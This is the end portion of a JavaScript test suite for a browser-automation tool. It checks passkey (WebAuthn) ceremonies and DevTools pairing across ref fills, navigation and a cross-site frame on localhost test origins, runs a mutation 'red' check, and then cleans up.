              watchAttach: own.filter((x) => x.method === 'Target.attachToTarget').length, watchDetach: own.filter((x) => x.method === 'Target.detachFromTarget').length };
          };
          const fillSaid = (x) => `exit ${x.exit} («${x.said}»); beside the watch ${x.opened} socket(s): attach ${x.attach}, queryAXTree ${x.axRead}, detach ${x.detach}; on the watch's own socket attach ${x.watchAttach}, detach ${x.watchDetach}`;
          // the ceremony the page asks (the stored passkey's own id allowed), its outcome as the page gets it, bounded
          const ceremony = async () => {
            const n0 = stored();
            const ask = `(async () => { try { const c = await Promise.race([navigator.credentials.get({ publicKey: { challenge: new Uint8Array(32), rpId: 'pk.localhost', allowCredentials: [{ type: 'public-key', id: Uint8Array.from(atob(${JSON.stringify(Buffer.from(CID, 'base64url').toString('base64'))}), (ch) => ch.charCodeAt(0)) }], userVerification: 'preferred', timeout: 6000 } }), new Promise((r) => setTimeout(() => r('no-reply'), 7000))]); return c === 'no-reply' ? 'no reply in 7 s' : (c ? 'ok' : 'null'); } catch (e) { return (e && e.name) || 'Error'; } })()`;
            const c = await watchCall('Runtime.evaluate', { expression: ask, awaitPromise: true, returnByValue: true, userGesture: true }, 9000);
            const outcome = c && c.result && c.result.result ? String(c.result.result.value) : (c && c.late ? `no answer in ${c.late} ms` : String((c && c.error && c.error.message) || '(none)').slice(0, 160));
            return { outcome, completed: outcome === 'ok', storedBefore: n0, storedAfter: stored() };
          };
          const p0 = pairing();
          T.tab = { opened: o0.code, watched: !!(tabOf() && tabOf().sid), paired: !!p0 };
          T.s0 = { auth: await known() };
          console.log(`  · (0) ${tag}: the product's own pairing on the tab (${T.tab.paired}), ONE stored passkey for pk.localhost in its store (${T.planted}): ${knownSaid(T.s0.auth)}`);
          if (full) {
            // (1) the selector fill: no socket beside the watch — the same pairing, known
            T.s1 = await fillCounted('#u', `${PKO}#${PKU}/user`);
            T.s1.same = pairing() === p0; T.s1.auth = await known();
            console.log(`  · (1) the selector fill (#u): ${fillSaid(T.s1)}; the pairing the same one ${T.s1.same}, ${knownSaid(T.s1.auth)}`);
          }
          // (2) THE FILL BY A SNAPSHOT REF: one socket beside — when the verb returns, the CURRENT pairing known and paired again, said once
          const before2 = pairing(), w2 = words.length;
          const snap = await run(['snapshot', '-i']);
          T.s2 = await fillCounted(findRef(snap.out, /User/i), `${PKO}#${PKU}/user`);
          T.s2.pairedAgain = !!pairing() && pairing() !== before2; T.s2.auth = await known();
          T.s2.words = words.slice(w2).filter((x) => /was gone after a ref's resolution — paired again/.test(x)).length;
          console.log(`  · (2) the ref fill (${T.s2.target}): ${fillSaid(T.s2)}; when it returned the current pairing ${knownSaid(T.s2.auth)}, paired again ${T.s2.pairedAgain}, the product's own words of it ${T.s2.words} time(s)`);
          // (3) THE CEREMONY THE PAGE ASKS — THE PROOF
          T.s3 = await ceremony();
          console.log(`  · (3) the ceremony the page asked after it: ${T.s3.outcome}; the stored passkey's count ${T.s3.storedBefore} → ${T.s3.storedAfter}`);
          if (full) {
            // (4) after a navigation of the tab
            const o4 = await run(['open', `${PKO}/one?again=r9246`]);
            await sleep(300);
            T.s4 = { opened: o4.code, auth: await known() };
            console.log(`  · (4) after a navigation of the tab: the pairing ${knownSaid(T.s4.auth)}`);
            // (5) THE FRAME ROAD: a field in a frame of ANOTHER site (pkf.localhost: a process of its own)
            const o5 = await run(['open', `${PKO}/xframed?src=${encodeURIComponent(PKF + '/xsignin-post')}`]);
            const hello5 = await until(async () => { const r = await run(['eval', "(document.getElementById('got') || {}).textContent || ''"]); return /pkf\.localhost/.test(r.out) ? r : null; }, 20000, 300);
            T.s5 = { opened: o5.code, frame: !!hello5 };
            const snap5 = hello5 ? await run(['snapshot', '-i']) : { out: '' };
            Object.assign(T.s5, await fillCounted(findRef(snap5.out, /Account/i), `${PKFO}#${PKFU}/user`));
            T.s5.auth = await known();
            T.s5.c = await ceremony();
            console.log(`  · (5) the frame road (a frame of pkf.localhost loaded ${T.s5.frame}): ${fillSaid(T.s5)}; the top page's pairing then ${knownSaid(T.s5.auth)}; a ceremony there: ${T.s5.c.outcome} (count ${T.s5.c.storedBefore} → ${T.s5.c.storedAfter})`);
          }
          console.log(`  · ⑥ r9246 ${tag}, MEASURED: ${JSON.stringify(T)}`);
          return T;
        } finally {
          try { dPK.disarm(w.prof.id, `r9246-${tag}-end`); } catch { }
          try { dPK.shutdown(); } catch { }
          w.swapDialogs(w.dialogs); await w.dialogs.arm(w.prof.id); await run(['open', `${SITE}/plain`]);
          try { fs.rmSync(pkDir, { recursive: true, force: true }); } catch { }
        }
      };
      const T = await scene6(D);
      const formed0 = T.planted && T.tab.watched && T.tab.paired && T.s0.auth.known;
      if (!formed0) skip(`⑥ r9246: the scene did not form — the store planted (${T.planted}), the tab watched (${T.tab.watched}), paired (${T.tab.paired}), known at (0) (${!!(T.s0.auth && T.s0.auth.known)}); nothing below is judged`);
      else {
        if (T.s1.exit === null) skip('⑥ r9246 (1): the selector fill did not answer'); else ok(T.s1.exit === 0 && T.s1.opened === 0 && T.s1.same && T.s1.auth.known, '⑥ r9246 (1) the selector fill opens no socket beside the watch: the same pairing, KNOWN', T.s1);
        if (T.s2.exit === null || !T.s2.target) skip('⑥ r9246 (2): the ref fill did not form (no ref, or no answer)'); else ok(T.s2.exit === 0 && T.s2.auth.known && T.s2.pairedAgain && T.s2.words === 1, '⑥ r9246 (2) THE FILL BY A SNAPSHOT REF: when the verb returns the watch\'s CURRENT pairing is KNOWN, paired again, the product\'s own words of it said once (its socket beside the watch counted)', T.s2);
        ok(T.s3.completed && T.s3.storedAfter === T.s3.storedBefore + 1, `⑥ r9246 (3) THE PROOF: the ceremony the page asks after the ref fill COMPLETES — the page ok, the stored passkey's count ${T.s3.storedBefore} → ${T.s3.storedAfter}`, T.s3);
        ok(T.s4.auth.known, '⑥ r9246 (4) after a navigation of the tab: the pairing KNOWN', T.s4);
        if (!T.s5.frame || T.s5.exit === null || !T.s5.target) skip(`⑥ r9246 (5): the frame road did not form (the frame loaded ${T.s5.frame}, its ref ${T.s5.target})`); else ok(T.s5.exit === 0 && T.s5.auth.known && T.s5.c.completed, `⑥ r9246 (5) THE FRAME ROAD: after the frame's fill (beside the watch ${T.s5.opened} socket(s), the watch's own frame attach ${T.s5.watchAttach} / detach ${T.s5.watchDetach}) the top page's pairing is KNOWN and a ceremony there completes`, T.s5);
        // ITS RED: the release's road — the ref resolve tells no door AND the sign-in judges by the id (row 2588's reading): no completion
        const bdSix = fs.readFileSync(path.join(REPO, 'src/server/browser-dialogs.js'), 'utf8');
        const noDoor = editAnchor(bdSix, "        await tabLetGo(w.profileId, e.targetId, 'a ref\\'s resolution', { hard: !!(await rEnd.wait()).hard });", '        await rEnd.wait();', 'src/server/browser-dialogs.js');
        const releaseRoad = editAnchor(noDoor, "      if (!person && e.pk.auth && !personTab(w, e) && (await pkReadBack(w, e)) === 'lost') await pkReviveNow(w, e, 'at a sign-in');", '      if (false) await pkReviveNow(w, e, \'at a sign-in\');', 'src/server/browser-dialogs.js');
        const R = await scene6(MUT.load('src/server/browser-dialogs.js', releaseRoad, 'r9246-release-road'), { full: false, tag: 'red' });
        if (!(R.planted && R.tab.paired && R.s2 && R.s2.target)) skip('⑥ r9246 RED: its scene did not form');
        else ok(!R.s3.completed, `⑥ r9246 (3) RED «the release's road» (the ref resolve tells no door; the sign-in judges by the id): the ceremony after the ref fill does NOT complete (${R.s3.outcome})`, R.s3);
      }
    }
  }
} finally {
  // B-33da (主开发 r8426): THE SUITE ENDS WHAT IT OPENED — on a red run and a green run alike, from the road its cleanup takes, before
  // its hub closes: the product's own closing verbs, then the line in the suites' form (any standing is the suite's own red)
  if (W_MAIN) {
    let e = null;
    try { e = await W_MAIN.endOwn(); } catch (err) { e = { named: 0, standing: [], said: [`the end itself threw: ${(err && err.message) || err}`] }; }
    for (const x of e.said) console.log(`  · the end said: ${x}`);
    try { await W_MAIN.close(); } catch { }
    console.log(`  · the run named ${e.named}; standing after its end: ${e.standing.length}`);
    ok(e.standing.length === 0 && e.named > 0, `nothing the run named stands after its end (the keeper's own records: each profile's driver daemon and its browser, with their trees)${e.standing.length ? ' — ' + e.standing.map((id) => `pid ${id.pid} (${id.as}, ${id.profileId})`).join('; ') : ''}${e.named ? '' : ' — the run named NOTHING: the end judged nothing'}`);
  }
  await pages.close();
  await evilPages.close();
  await evilPagesN4.close();
  await evilPagesN1.close();
  await evilPagesRapid.close();
  cleanup();
}

console.log(`\n${fail ? `${fail} FAILED` : 'ALL PASS'} (${pass}${skipped ? `, ${skipped} skipped` : ''})`);
process.exit(fail ? 1 : 0);
